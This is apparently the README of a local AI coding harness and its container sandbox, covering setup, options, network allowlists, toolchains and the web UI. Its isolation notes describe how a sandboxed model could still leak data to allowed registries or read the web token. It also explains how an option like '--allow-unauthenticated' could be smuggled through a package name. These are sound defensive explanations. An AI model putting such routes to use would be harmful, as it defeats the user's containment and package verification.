# momo-coding-harness

A local AI coding assistant that connects to a running [Ollama](https://ollama.com) or [llama.cpp](https://github.com/ggml-org/llama.cpp) server. It runs in your terminal as a split-pane TUI and can read, edit, and manage files in your project via tool calls.

momo sends nothing anywhere except to the model server you point it at: no telemetry, no accounts, no update checks, and the web UI loads nothing from the internet. The only other network tools, `fetch_url` and `web_search`, are off by default and reset to off at every launch. With a local model server, nothing leaves the machine.

## Requirements

- Python 3.14+ (uses `/opt/homebrew/bin/python3.14` by default)
- One of:
  - A running **Ollama** instance with at least one tool-calling capable model (e.g. `qwen3.5:9b`, `qwen2.5-coder`, `mistral-nemo`), or
  - A running **llama.cpp** server with Jinja chat templates enabled (required for tool calling), e.g. `llama-server -m model.gguf -c 8192 --port 8080`. Current builds enable Jinja by default; on older builds add `--jinja`, and never start it with `--no-jinja`. The default `--reasoning-format auto` already returns the model's reasoning separately, so it shows as thinking output; with `none`, it is recovered from `<think>` tags instead.

## Setup

```bash
/opt/homebrew/bin/python3.14 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
```

**No third-party package is required.** The TUI (`curses`), the web UI (`http.server`) and the Ollama and llama.cpp clients (`http.client`) all use the Python standard library, so momo runs in a virtualenv with nothing installed. `requirements.txt` only adds optional features (about 22 MB):

| Package | Adds | Without it |
|---|---|---|
| `tree-sitter` + grammar wheels | Code navigation tools and the code index | Those tools are not offered |
| `pypdf` | PDF attachments in the web UI | PDFs are rejected; text files still work |
| `Pillow` (not in `requirements.txt`) | For `view_image`, `/attach` and `--attach`: scales images down to 1568 px on the longer edge, turns phone photos upright, converts WebP to PNG (the web UI does this in the browser) | Those images are sent as they are |

`--web-tls auto` additionally uses the `openssl` command, which macOS and Linux ship.

Talking to the model server needs no client library either. Both backends are reached over plain HTTP(S): HTTPS servers are verified against the system certificate store, and proxy environment variables are not used for the model connection (use an SSH tunnel for a server behind a proxy or jump host). For Ollama, `OLLAMA_API_KEY` is used as the Bearer token when none is set with `/token`.

## Running

```bash
python momo-coding-harness.py
```

Options:

| Flag | Default | Description |
|---|---|---|
| `--provider` | last-used or `ollama` | LLM backend: `ollama` or `llamacpp` |
| `--host` | `11434` (ollama) / `8080` (llamacpp) | Backend base URL |
| `--model` | `qwen3.5:9b` | Model name (llama.cpp serves whatever model it was launched with) |
| `--workspace` / `--workdir` | the last session's workspace, else `.` | Root for all file operations. Given a path, momo reopens the last session used there, or starts an empty one. See [Sessions](#sessions-1) |
| `--context` | auto-detected | Override context token limit (default: half the model's maximum) |
| `--mode` | `design` | Starting mode (`design`, `chat`, `plan`, `coding`, or `momo`) |
| `--max-tool-result` | `0` (unlimited) | Max chars returned by a single tool call |
| `--run-mode` | last `/run-mode`, else `new` | `new`: `run_command` saves its output to a log and returns a view of it; `classic`: returns all of it (see [Command output](#command-output)) |
| `--run-output-limit` | last setting, else `0` (off) | Characters in `run_command`'s default view in run mode `new`; `0` = the whole output |
| `--tools-discover` | last `/tools discover`, else `off` | Which tools are listed in the prompt and declared only once the model loads them: `off` (none), `extensions` (custom, workspace and MCP tools) or `all` (also rarely needed built-ins). See [Loading tools on demand](#loading-tools-on-demand) |
| `--think` | last used / `on` | Thinking level: `off`, `on`, or an effort level (`low`, `medium`, `high`, `xhigh`, …) for models that take one. See [Thinking level](#thinking-level) |
| `--no-think` | off | Same as `--think off` |
| `--think-history` | last used / `turn` | Send the model's own reasoning back to it: `off`, `turn` (since your last message) or `all`. See [Sending reasoning back](#sending-reasoning-back) |
| `--think-keep` | last `/think-keep`, else `off` | How much of its earlier reasoning the model gets back: `lean`, `more` (×2), `most` (×4), or `off` (all of it). See [Trimming the reasoning sent back](#trimming-the-reasoning-sent-back) |
| `--cavecat` | last `/cavecat`, else `off` | `on`: compress plans, tool text and command output, and keep replies short, to save tokens; `off`. See [Cavecat mode](#cavecat-mode) |
| `--max-output-tokens` | last setting, else `25000` | Most tokens one model reply may take, reasoning included; `0` = no cap. See `/max-output-tokens` |
| `--think-budget` | last `/think-budget`, else `8000` | Reasoning tokens one streamed reply may take before it is stopped and the model asked to act; `0` = off. See [Reasoning watch](#reasoning-watch) |
| `--think-repeat` | last `/think-budget repeat`, else `on` | `on`: stop streamed reasoning that keeps repeating itself; `off`. See [Reasoning watch](#reasoning-watch) |
| `--reply-repeat` | last `/think-budget reply-repeat`, else `on` | `on`: stop a streamed reply whose text keeps repeating itself; `off`. See [Reasoning watch](#reasoning-watch) |
| `--session-titles` / `--no-session-titles` | last `/session-titles`, else on | Let the model title the session while you're idle |
| `--image-prep` | last `/image-prep`, else `on` | Shrink, turn upright and convert images before they are stored and sent, or `off` to send them as they are. See [Images](#images) |
| `--progress-note` | last `/progress-note`, else `on` | A note to the model after many tool calls in a row that changed nothing, or `off`. See [Progress note](#progress-note) |
| `--plan-questions` | last `/plan questions`, else `on` | Plan mode: a first `create_plan` made before any question to you is sent back once, or `off`. See [Ask before planning](#2-ask-before-planning) |
| `--loop-guard` | last `/loop-guard`, else `3` | Repeats of one tool call (or one error) that count as a loop, or `off`. See [Loop guard](#loop-guard) |
| `--loop-resets` | last `/loop-guard resets`, else `2` | Loop resets per turn before the turn stops; `0` = stop at the first loop |
| `--undo-max` | last `/undo-max`, else `20` | Turns of file checkpoints `/undo` can go back before the oldest is dropped; `0` = no cap (back to the last `/keep`). See [Undoing file changes](#undoing-file-changes) |
| `--no-stream` | off | Wait for complete replies instead of streaming them as they are generated (streaming is on by default, in the TUI and the web UI) |
| `--web` / `--no-web` | on | Serve the browser chat UI alongside the TUI |
| `--web-host` | `127.0.0.1` | Interface for the web UI (a non-loopback host requires an access token) |
| `--web-port` | `8765` | Port for the web UI |
| `--web-token` | generated off-loopback | Access token for the web UI |
| `--web-tls` | `off` | `auto`: serve the web UI over HTTPS with momo's own local CA (needs the `openssl` command, see [HTTPS](#https)) |
| `--web-cert` / `--web-key` | — | Serve the web UI over HTTPS with your own certificate |
| `--web-insecure` | off | Plain HTTP **without** an access token, even off loopback (trusted networks only) |
| `--web-only` | off | Run only the web UI, without the terminal UI (`--headless` is its old name, still accepted) |
| `--web-public-url` | — | The address to show for the web UI when it is reached through a port mapping or proxy (momo-box sets it) |
| `-p` / `--prompt` | — | Run one prompt without any UI and exit. See [Headless runs](#headless-runs) |
| `--attach PATH` | — | With `-p`: attach a text, PDF or image file to the prompt (repeatable) |
| `--environment-note` | — | An extra line for the system prompt's environment block (repeatable, not saved). See [Containers](#containers-momo-box) |
| `--turn-marker` | — | A JSON file rewritten after every finished turn, for a watcher outside momo (momo-box's sync) |

The chosen provider is saved and reused on the next launch (and restored per session). The status bar shows the active backend as `VIA: <provider>`.

Example targeting a specific project and remote Ollama instance:

```bash
python momo-coding-harness.py --workdir ~/projects/myapp --model qwen3-coder:30b --host http://192.168.1.10:11434
```

Example targeting a local llama.cpp server:

```bash
python momo-coding-harness.py --provider llamacpp --host http://localhost:8080 --workdir ~/projects/myapp
```

## Headless runs

`-p TEXT` runs one prompt to completion without the TUI or the web UI, for scripts, CI jobs and git hooks:

```bash
python momo-coding-harness.py -p "why does test_parse fail?" --mode coding
pytest -x 2>&1 | python momo-coding-harness.py -p "explain this failure"   # piped stdin is attached
python momo-coding-harness.py -p "what is wrong in this UI?" --attach shot.png   # a picture, for a vision model
python momo-coding-harness.py -p - < task.md                               # the prompt itself from stdin
```

- **Output:** the final answer goes to stdout, so it can be piped or captured. Progress (tool calls, file edits, notes, questions and their automatic answers) goes to stderr. `--quiet` turns the progress off.
- **Questions:** nobody is there to answer them, so momo answers automatically and nothing blocks. Confirmations (`/run-confirm`, network writes, MCP and tool approvals) answer **no**, and `--yes` makes them answer yes. A question from the model gets "no user is available, decide yourself", and `ask_choice` lets the model pick. In plan mode the plan is approved and runs, and a TDD gate that keeps failing pauses the plan. The system prompt also tells the model it is a non-interactive run.
- **Mode:** the same rule as a fresh start: `--mode`, else the last mode you used, else design (read-only). Pass `--mode coding` for a run that should edit files.
- **Session:** each run starts a new session, saved like any other, so you can open it later in the TUI or the web UI. `--continue` continues the workspace's last session, and `--session NAME` continues a given one.
- **Stdin:** with `-p TEXT`, a pipe or a redirected file on stdin is attached to the prompt. A pipe that sends nothing within 3 s is skipped with a note, so a CI runner that leaves stdin open can't hang the run.
- **`--timeout SECS`** stops the run after that many seconds.

| Exit code | Meaning |
|---|---|
| `0` | The run finished |
| `1` | Error: the backend is unreachable, the server returned an error, or momo crashed |
| `2` | Bad command-line arguments |
| `3` | An approved plan stopped before its last step (paused, or a TDD gate kept failing) |
| `124` | `--timeout` reached |
| `130` | Interrupted (Ctrl+C or SIGTERM); the session is still saved |

## Containers (momo-box)

`./momo-box` runs momo in a container (Docker or Podman). The container holds a clean clone of a workspace and nothing else: no home folder, credentials or other files from your machine. It serves either a headless run or the web UI, and it talks to your inference server, local or remote. The model's work comes back as a git branch, never as writes to your files.

```bash
./momo-box run -p "why does test_parse fail?" --llm http://localhost:9931 --provider llamacpp -- --mode coding
./momo-box web --name fix-auth --llm http://localhost:11434               # prints the web UI address
./momo-box stop fix-auth                                                   # final sync; keeps the box
./momo-box start fix-auth                                                  # again, with the same settings
```

- **In:** the source repo (`--repo PATH|URL`, default `.`, at `--ref`, default HEAD) goes in as a git bundle of that one commit's history. Other branches, tags and stashes stay out unless you pass `--all-refs`. A URL is cloned on the host first, using your credentials, so private repos work and the container never holds a key. `--with-uncommitted` also brings your uncommitted changes, as a commit of their own. `--empty` starts from an empty repo. Git submodules and Git LFS content do not travel in a bundle: the box gets empty folders and pointer files, and momo-box says so when it sees them.
- **Out:** after every finished turn (web) or at the end (`run`), the box's work lands as branch **`momo/<name>`** in the source repo. The model's commits are kept, and uncommitted work becomes one extra commit. Your checkout is never touched, so review with `git diff main momo/<name>` and merge as usual. If you committed on `momo/<name>` yourself, or have it checked out, the sync goes to `momo/<name>-incoming` instead. `momo-box sync NAME` syncs on demand. Files over 10 MB and git-ignored files stay out. Interrupting a `run` (Ctrl-C, or closing the terminal) stops the box and lands what it had. If landing fails, the box is kept so that `momo-box sync NAME` can retry.
- **Model server:** `--llm` is the URL as seen from this machine; `localhost` is rewritten to the container host's name for you. Before building, momo-box asks the server from this machine and warns when nothing answers, or when it answers like the other provider (`--provider`); without `--llm` and `--provider` the box expects Ollama at `localhost:11434`, and the warning says so. On Linux with Docker the server must listen on `0.0.0.0` or the docker bridge, not only `127.0.0.1`.
- **Web UI:** published on `127.0.0.1:--port` (default 8765) with an access token. `momo-box url NAME` prints the address again.
- **Boxes:** without `--name` a box is thrown away after the run. With `--name` its workspace and sessions are kept: `momo-box run --name X -p … -- --continue` picks up where it left off. A kept box stays what it was made from: the repo and the commit (`--name X --repo other` stops with an error, so use a new name for another repo), and later `start` and `prepare` detect its toolchain from that commit, not from your current checkout. `rm X` keeps the `momo/X` branch; a new box called X then lands on `momo/X-incoming` rather than moving it. A box name can't end in `-incoming`. `momo-box ls` lists boxes (and restarts the background sync of a running web box if it died), `logs NAME`, `stop NAME`, `start NAME`, `rm NAME`.
- **Limits:** `--memory 8g`, `--cpus 4`, `--pids 512` (processes and threads) and `--tmp-size 2g` (the box's `/tmp`). Disk use of the workspace and caches is not limited. See [Low memory](#low-memory) for small machines.
- Everything after `--` goes to momo itself (`--mode coding`, `--yes`, `--timeout 600`, …).

### Network modes

| `--net` | The model can reach | For |
|---|---|---|
| `pull` (default) | the package registries of the project's toolchains (Maven Central, Gradle, npm, PyPI, crates.io, Go, …), through an allowlist proxy that is already configured for pip, npm, Maven, Gradle, cargo, go and git | everyday work: building, updating versions, adding dependencies |
| `locked` | nothing but the model server | the strongest isolation; dependencies come from `prepare` |
| `open` | the internet, every port on this machine, and your local network | when isolation does not matter |

In every mode the web UI comes in and the model server is reachable. In `pull` and `locked` mode the box sits on an internal network with no route out, and a small gateway container is the only way through. The gateway does three things:

- **Model server:** it forwards inference requests only (`--llm-filter on`, the default for an `http://` server). The box can chat, list models and count tokens, but not reach the rest of the server's API, such as pulling, deleting or pushing models on Ollama. An `https://` server is tunnelled as is and cannot be filtered. `--llm-filter off` forwards everything.
- **Web UI:** it publishes the UI to `127.0.0.1`.
- **Registries (`pull`):** it runs the allowlist proxy. A Maven project gets Maven's registries, a Node project npm's, and so on; a project with no recognised build files gets them all. A refused host gets a 403 that says how to allow it: add it to `.momo/network.json` (below), pass `--allow-host`, or run `momo-box allow NAME HOST` (at once while the box runs; it is saved with the box, so it also holds after a restart). `momo-box netlog NAME` shows what was allowed and refused, and which rule decided, as well as the requests the model filter passed or refused. A build wrapper that downloads from a host momo-box does not know is not allowed automatically; momo-box names the host so you can decide.

**What `pull` does and does not stop.** It stops the box from reaching arbitrary hosts, your machine and your network. It does not make leaking impossible: the proxy does not inspect TLS, so anything an allowed registry accepts can be sent to it. Registries have upload APIs, and a token for one could arrive in the box through text the model reads. For source you cannot afford to leak, use `locked`.

### Network rules in the repo

A repo can state which hosts its box may reach, and what the model should know about the network, in `.momo/network.json`:

```jsonc
{
  "instructions": "Maven and npm resolve through our Nexus mirror. Never add <repositories> to pom.xml or registries to .npmrc; ask the user if a dependency is missing.",
  "replace_defaults": true,                       // drop the toolchains' public registries
  "allow": {                                      // host → reason (a plain list works too)
    "nexus.corp.example": "company Maven and npm mirror",
    "git.corp.example:7999": "internal git over HTTPS",
    "*.cdn.corp.example": "artifact CDN",
    "github": "GitHub's hosts"                    // a group
  },
  "deny": {"repo1.maven.org": "use the Nexus mirror"}
}
```

- **Entries** are a host, `*.domain` (the domain and everything under it), `host:port`, an IP address, a group (`github`) or an `http(s)://` URL. A URL counts as its host: the proxy sees only the host of an HTTPS request, so a path in it can't be enforced, and momo-box says so. A plain host opens port 443 (and 80 for plain HTTP); `host:port` opens that port only.
- **Precedence**, strongest first: your own hosts (`--allow-host`, `momo-box allow`), then the repo's `deny`, then its `allow` (and `box.json` `"pull_hosts"`), then the toolchains' registries, which `"replace_defaults": true` drops. An `allow` that one of the repo's own denies overrides has no effect, and momo-box warns about it.
- **Instructions** go to the model with the rest of its environment note, with the hosts the project allows and their reasons, and the hosts it refuses on purpose. A denied host's 403 carries the deny's reason.
- **Approval:** the file widens what the box may reach and talks to the model, so momo-box shows it, with a summary of the rules, and asks once per version, like `box.json`. It is read whatever the toolchain source is, so it does not stop toolchain detection.
- **Where it applies:** a `pull` box and the dependency prefetch of `pull` and `locked` boxes. An `open` box has no proxy, so only the instructions apply there. Git over SSH never goes through the proxy; use HTTPS remotes.

`momo-box detect` prints the effective allowlist with each entry's reason.

### Watching a box

- **In the box's web UI** the header badge and the [Setup panel](#setup-panel) show the box: its diagram, allowlist and live network decisions, sync history, toolchain and safeguards.
- **`momo-box dash`** serves a page on `127.0.0.1` (with its own token) that shows every box on this machine the same way, with a link to each box's UI, each box's and gateway's memory (`docker stats`), and how much of the engine's memory the boxes use together. It only reads, and like `ls` it restarts the background sync of a running box if it died. `--port` picks the port, `--no-open` prints the address instead of opening a browser.

The data comes from `~/.cache/momo-box/boxes/<name>/status/`, which momo-box writes: `setup.json` when the box starts, `sync.json` after every sync attempt (plus a heartbeat), `net.json` from the gateway's decision log, which also records the model filter's requests, and `stats.json` with the gateway's memory every 15 s (the box reads its own memory from its cgroup). The folder is mounted read-only at `/run/momo-box`: the model can read it but cannot fake it. It holds no token and no paths on your machine. A box created before this version has no such folder; recreate it to see it.

### Toolchains

The box image is the project's own toolchain image with momo added on top. momo brings its own Python under `/opt/momo`, kept off `PATH`, so any glibc base image works and the project's tools are what the model sees. Where the toolchain comes from, first match wins:

1. `--preset java|gradle|cpp|node|rust|go|python`, `--base IMAGE`, `--packages "cmake ninja-build"`
2. `.momo/box.json` in the repo:
   ```json
   {"base": "maven:3.9-eclipse-temurin-21", "packages": ["cmake"],
    "prepare": ["mvn -B -q dependency:go-offline"], "pull_hosts": ["github"],
    "env": {"MAVEN_OPTS": "-Xmx1g"}, "dockerfile": ".momo/box.Dockerfile"}
   ```
   `dockerfile` is for anything more (SDKs, vcpkg): it starts with `ARG MOMO_BOX_BASE` / `FROM ${MOMO_BOX_BASE}` and is built on top. `base` may be pinned by digest (`image@sha256:…`). `packages` (and `--packages`) are package names only, optionally with an apt version or architecture (`cmake=3.25.1-1`, `libc6:arm64`): a name that starts with `-` or holds shell characters is refused, since the package manager would read it as an option (`--allow-unauthenticated` turns off apt's signature check).
3. `.devcontainer/devcontainer.json`: its `image`, or its Dockerfile. Features are not supported.
4. Detection from the build files: `pom.xml` → Maven + the JDK from `<maven.compiler.release>`, `build.gradle(.kts)` → Gradle + the JDK from `jvmToolchain(N)`, `CMakeLists.txt` → gcc + cmake/ninja, `package.json` → Node (`.nvmrc`, `engines`), `Cargo.toml`, `go.mod`, `pyproject.toml`. `.tool-versions` is read too. In a mixed repo, the other toolchains are added as Debian packages.
5. Plain Debian with git.

The base image needs glibc and a package manager (apt, dnf, microdnf, yum or zypper); Alpine is refused. Its existing uid-1000 user (`ubuntu`, `node`, `gradle`, …) runs momo, with its home moved to `/home/momo` so that Java's `user.home` is writable. Older builds of an image are removed when a new one is built.

`momo-box detect` shows what it would use and why; `detect --write` saves it as `.momo/box.json` for you to pin and commit. Images are cached under a hash of the toolchain, so they rebuild only when it changes. A `box.json` or devcontainer comes from the repo, and building it runs its code, so momo-box shows it, with any Dockerfile it names, and asks once per version. The approval is kept in `~/.momo-harness/box-approved.json`, and `--yes` skips the question.

**`prepare`** pre-fetches dependencies in a throwaway container before momo starts. In a `pull` or `locked` box it reaches only the registries on the allowlist, through the gateway, so the project's build scripts never run with the open internet; a `locked` box loses that access again before momo starts. `--prepare-net open` runs it on the open network instead, and an `open` box always does. A command with a leading `-` is best effort: the Maven and Gradle presets run the tests once that way, because `go-offline` misses test-time artifacts such as Surefire's JUnit provider, and the project's tests may fail at that point. It runs again only when its commands or the build files they depend on change, or on `momo-box prepare NAME`. A `locked` box can then build offline (`mvn -o`, `gradle --offline`, …). `--no-prepare` skips it.

### Low memory

A box itself needs little: momo, a small supervisor, the sync watcher and the gateway take about 100 MB together. What fills memory is the project's build: a JVM or Node sizes its heap from the memory it sees, and Gradle leaves a daemon running after every build. On a small machine:

- **`--low-mem`** caps the box at 1 GB (unless you pass `--memory`), so the JVM and Node size their heaps to that, and the box can't starve your other containers. Gradle runs without a daemon and Kotlin compiles in-process, with a 512 MB build heap. momo's code index gets 32 MB instead of 100 MB. The model is told that memory is tight.
- It turns itself on when the container engine has less than 4 GB (Docker Desktop's default VM is 2–8 GB; Settings → Resources sets it), and says so. `--no-low-mem` turns it off. `start` and `prepare` keep the box's setting.
- In every box, momo builds its code index in its own process, not in a pool of worker processes (up to 8, one per core the engine reports). `-- --index-workers N` brings the pool back.
- **Slim base images:** the Python, Node and Rust presets use their `-slim` images, roughly 600–800 MB smaller. They have no C compiler, so a dependency that builds native code (some pip and npm packages) fails until you start the box with **`--full-base`**, set `"full_base": true` in `.momo/box.json`, or add `build-essential` to its `packages`. The model is told so as well.
- **Disk:** every momo or toolchain change builds a new image, and Docker keeps the build cache. `docker builder prune` frees it; `docker system df` shows how much there is.

### What the box isolates

The model runs as an unprivileged user (uid 1000) with no capabilities, `no-new-privileges` and a read-only root filesystem. It can write only to the workspace, its home folder (sessions, caches) and `/tmp`. It cannot see your files, keys or other projects, and in `pull`/`locked` mode it cannot reach your network. The engine's own isolation (Docker Desktop's VM, Podman's machine on macOS, rootless Podman on Linux) is the outer boundary.

What it does not do:

- **Inside the box the model is unrestricted.** It runs as the same user as momo, so it could read the web token or change momo's settings there. The token keeps other local processes and pages out of the UI, not the model.
- **A landed branch is untrusted code.** momo-box checks the objects it fetches and never runs anything from them, but review `momo/<name>` before you build or merge it, as you would a pull request.
- **Base images are yours to trust.** They are pulled by tag unless you pin a digest.
- **What momo-box adds to the image is pinned.** momo's own Python is the official `python` image's (Docker Official Images, like the Debian base), pinned by digest and made self-contained by `container/bundle-python.sh`, so nothing is downloaded for it; it needs glibc 2.35 or newer in the base image (Ubuntu 22.04, Debian 12 and later), and the build says so when a base is older. `update.py --python-image [X.Y.Z]` moves the pin. Its extras (tree-sitter grammars, pypdf) are wheels committed in `container/wheels/<arch>/` and installed with `pip --no-index --require-hashes`, so a build never asks PyPI for anything. `.venv/bin/python container/wheels/update.py` refreshes them from `requirements.txt` (review the diff: what you commit is what every box runs), and `--check` verifies them without downloading. Every build step but the two package-manager ones (`patchelf` in the first stage, `git ca-certificates` and your packages in the second) runs with `RUN --network=none`, so the engine keeps it offline. That needs BuildKit on Docker (`buildx`: Docker Desktop has it; on Linux install `docker-buildx-plugin`); momo-box says so before building. momo-box only ever starts a container from a local image (`run --pull=never`): an image it built is never looked up on a registry, where `momo-box/<project>` would be anyone's namespace. Pull an `--image` yourself first.

momo-box finds Docker Desktop's CLI (and the Podman installer's) in their usual folders when `docker` is not on your `PATH`, for example when `/usr/local/bin/docker` is a broken link to Docker's installer image.

**Podman** works in place of Docker: momo-box uses Docker when it finds it, else Podman, and `--runtime podman` (or `MOMO_BOX_RUNTIME=podman`) picks Podman when both are installed. On macOS, run `podman machine init --memory 4096 && podman machine start` once; with less than 4 GB the box runs in low-memory mode, as on Docker. momo-box handles where Podman differs from Docker for you:

- Base images go to Podman fully named (`docker.io/library/gradle:8-jdk21`), so its short-name rules never stop to ask. A Dockerfile of your own (`.momo/box.json`, devcontainer) is built as written, so name its `FROM` images in full.
- `--read-only` gets `--read-only-tmpfs=false` and a 64 MB `/dev/shm`, so the same folders are writable as on Docker.
- The gateway resolves outside names past the box network's DNS (Podman's internal networks answer "no such name" for them); the box itself still resolves nothing outside.
- Podman's macOS file sharing hides a status file for a few seconds after the host replaces it; the Setup panel keeps the last copy in the meantime.

Tested on Docker Desktop and on Podman 6.1 (macOS, arm64, the machine's default rootful mode). Not yet tested: rootless Podman on Linux, Docker on Linux reaching a model server on the host, and an `https://` model server in `pull`/`locked` mode. `MOMO_BOX_LIVE=1 .venv/bin/python -m pytest tests/test_container_live.py` runs a scripted check against your engine (`MOMO_BOX_RUNTIME=podman` for Podman).

`container/compose.yaml` (plus `compose.locked.yaml`) does the same with Docker Compose, without the automatic sync. `momo-box sync NAME --container C --land-repo PATH` lands such a container's work.

## Connecting to a remote Ollama host

If your Ollama instance is hosted remotely and protected by an API key, set the host and token once the harness is running:

```
/host https://my-remote-ollama.example.com
/token sk-your-api-key-here
```

The token is sent as a `Authorization: Bearer <token>` header on every request.

**Security notes:**

- The token is **never written to disk** — it is not saved to the session JSON, the log file, or the input history. It disappears when the harness exits.
- When you type `/token <key>`, the key is masked in the chat display immediately: only the first 2 and last 3 characters are shown (e.g. `sk***ere`). The raw value is never displayed or echoed.
- The **host** *is* saved in the session, so it is restored automatically when the harness restarts and reloads your last session. Only the token must be re-entered (because it is never persisted); add a shell alias or a startup `/token` step if you connect to the same authenticated remote frequently.
- `/token` with no argument shows the current masked token (or "not set").
- `/clear-token` removes the token for the current session.

## Web UI

Besides the terminal UI, the harness serves a browser chat window that can do everything the TUI can. It starts automatically at <http://127.0.0.1:8765>, and its URL is printed as a `[system]` line in the TUI chat pane.

The web UI has **no external dependencies**. It is plain HTML/CSS/JavaScript served by Python's standard-library HTTP server, with no CDN scripts or web fonts and no build step. It works fully offline.

### Starting and stopping

| Command | Result |
|---|---|
| `python momo-coding-harness.py` | TUI **and** web UI (default) |
| `python momo-coding-harness.py --no-web` | TUI only, no server |
| `python momo-coding-harness.py --web-only` | Web UI only, no TUI. Prints the URL. Ctrl+C (or SIGTERM) saves the session and stops |
| `python momo-coding-harness.py --web-port 9000` | Serve on another port |
| `python momo-coding-harness.py --web-host 0.0.0.0` | Reachable from other machines. Requires an access token (see [Security](#security)) |

| Flag | Default | Description |
|---|---|---|
| `--web` / `--no-web` | on | Serve the web UI alongside the TUI |
| `--web-host` | `127.0.0.1` | Interface to bind. Any non-loopback host requires an access token |
| `--web-port` | `8765` | Port to listen on |
| `--web-token` | generated when needed | Use a fixed access token instead of a random one |
| `--web-tls auto` | off | HTTPS with momo's own local CA; `--web-tls-name NAME` adds a name or IP to the certificate |
| `--web-cert PEM` / `--web-key PEM` | — | HTTPS with your own certificate (the key may be inside the certificate file) |
| `--web-insecure` | off | Plain HTTP without a token; `--web-allow-host NAME` adds a name the Host check accepts |
| `--web-only` | off | Run the web UI without the terminal UI |

If the port is already in use, the TUI still starts and shows `Web UI failed to start on …` in the chat pane. In `--web-only` mode the harness exits with an error.

### One session, two windows

The browser and the terminal are two views of **the same session**, not separate conversations:

- A message typed in either window appears in both, and so do the model's replies, tool calls, diffs and command output.
- While the model works, both windows show it as busy. A message sent from either one while busy is **steered** into the running turn: the model sees it before its next request, after the tool calls it is making. If the turn has already ended by then, the message runs as the next turn. Esc drops queued messages, with a note (↑ brings them back).
- A question from the model (`ask_user`, a `run_command` confirmation, plan approval, or a `[y/N]` prompt from a command) can be answered from **either** window.
- Mode, model, host, context usage and plan progress are shared, so a change in one window shows up in the other.
- **View options are per window.** Hiding thinking output in the browser doesn't hide it in the TUI, and vice versa. The browser remembers its view options between visits (in `localStorage`).
- When a page is opened or reloaded, it replays the conversation so far. Loading a session with `/session <name>` from either window refreshes both.

### Layout

```
┌──────────────────────────────────────────────────────────────────────────┐
│ [◷][▭] ● momo  [ coding ▾ ]  exec 2/5  qwen3.5:9b ▾  ollama@localhost [≡]│  ← status bar
│ ~/projects/myapp                     CTX ▓▓▓▓▓▓░░░░ 58%   RUN: confirm   │
├──────────────────────────────────────────────────────────────────────────┤
│                              ┌───────────────────────────────────────┐   │
│                              │ add a --verbose flag to main.py       │   │  ← your message
│                              └───────────────────────────────────────┘   │
│  ▸ thinking (412 words)                                                  │  ← click to expand
│  I'll look at the argument parser first.                   [Copy]        │  ← reply (markdown)
│  ▶ read_file  path="main.py"                               ✓ 82 lines    │  ← click for args + result
│  ± main.py  (+2 −0)                                                      │  ← edit diff
│  │ 38 38 │     parser.add_argument("--no-think", ...)                  │ │
│  │    39 │ +   parser.add_argument("--verbose", action="store_true")   │ │
│  ┌─ ? momo asks ─────────────────────────────────────────────────────┐  │
│  │ Run this command? … $ pytest -q             [ Yes (y) ]  [ No ]   │  │  ← question card
│  └───────────────────────────────────────────────────────────────────┘  │
├──────────────────────────────────────────────────────────────────────────┤
│   /\   \  < mew~                                                         │  ← momo companion
│ ┌──────────────────────────────────────────────────────────────────────┐ │
│ ◷ also update the README                                   ✎ ×          │  ← queued while offline
│ │ Message momo…  (/ commands · @ files)                                │ │  ← input box
│ └──────────────────────────────────────────────────────────────────────┘ │
│ ⠋ thinking                                          [■ Stop] [Send ↵]    │
└──────────────────────────────────────────────────────────────────────────┘
```

- **Status bar**
  - **Sessions** (clock icon) opens the [session drawer](#sessions) and **Workspace files** (folder icon) opens the [workspace browser](#workspace-files). **Changes** (file ± icon) opens the [Changes drawer](#changes); its count says how many files momo changed since the last keep.
  - The **connection dot** is green while the page is connected to the harness and red while it reconnects. It reconnects on its own after a harness restart.
  - The **mode picker** switches between design, chat, plan, coding and momo, like `/design`, `/code` and so on, or Shift+Tab.
  - In plan mode a **plan type** selector (normal / TDD) sits next to it, like `/plan normal` and `/plan tdd`. It is locked while a plan is executing.
  - **Plan progress** (e.g. `exec 2/5`, `awaiting approval`) appears in plan mode. Clicking it, or the **Plan** button, opens the plan drawer.
  - Clicking the **model name** opens a model picker listing the models on the backend, like `/model`. llama.cpp serves a single model, so there the list is informational.
  - Also shown: provider@host and the working directory. The working directory is shortened from the front on narrow windows.
  - The **CTX meter** turns yellow at ≥ 75% and red at ≥ 90%, as in the TUI.
  - The **`THINK`** badge shows the [thinking level](#thinking-level). Clicking it opens a menu of the values the current model takes (e.g. off / on / low / medium / xhigh for Qwen3.8), plus your current choice, greyed out if the model can't take it. When the model gets something other than your choice, the badge shows both (`THINK: high→on`) and turns yellow. It shows `THINK: n/a` for a model that takes no thinking setting. Below the levels, **Send reasoning back** picks off / this turn / all turns ([`/think-history`](#sending-reasoning-back)). Under it, **Earlier reasoning kept** picks off / lean / more / most ([`/think-keep`](#trimming-the-reasoning-sent-back)).
  - The **`CAVECAT`** badge shows whether [cavecat](#cavecat-mode) is `off` or `on`, and is highlighted when it's on. Clicking it opens a menu to switch it, like `/cavecat`.
  - The **`RUN: auto` / `RUN: confirm`** badge toggles `run_command` confirmation (`/run-confirm`). A **`TOOLS: off`** badge appears when tools are disabled. Click it to turn them back on. A **`NET: on`** / **`NET: local`** badge appears when internet access is on; click it to turn it off. Both are also in View → Network. The **`INDEX`** badge shows the [code index](#code-index): `off`, build progress (`building 812/1873`), or files and memory against the budget (`312 files · 4MB/100MB`). While the index is off, clicking it turns it on. While it is on, clicking it opens a popover like the CTX one: a meter of memory against the budget, a stacked bar and one row per part of the index (file records, definitions, imports, identifiers, text signatures), the same split per language, and Rebuild / Save now / Turn off. It turns yellow when the index is over its memory budget and has dropped a part.
  - **Tools** (wrench icon) opens the [tool picker](#turning-tools-on-and-off) for the current mode: one checkbox per tool, grouped, with the **Tool calls** master switch on top. Hovering a tool shows its description. A small count on the icon says how many tools are off in this mode.
  - **Skills** (book icon, right of the wrench) opens the [skills](#skills) menu: every skill with a checkbox, its title, what it covers and roughly how many tokens it adds to the system prompt. Active skills are listed first, a filter narrows the list, and a count on the icon says how many are active.
  - **View options** (sliders icon, far right) opens the view options (below).
- **Conversation**
  - Replies **stream in** as they're generated, with a blinking cursor. Reasoning streams into an open *thinking…* block that folds away once the answer starts. When the reply is complete, it's re-rendered as markdown. Use `--no-stream` to turn streaming off.
  - Your messages are right-aligned bubbles. Replies are rendered as markdown: headings, lists, task lists, tables, code blocks, quotes and links. `[system]` lines and errors are monospace. Wide tables keep readable column widths and scroll sideways in their own box, with edge shadows showing there's more.
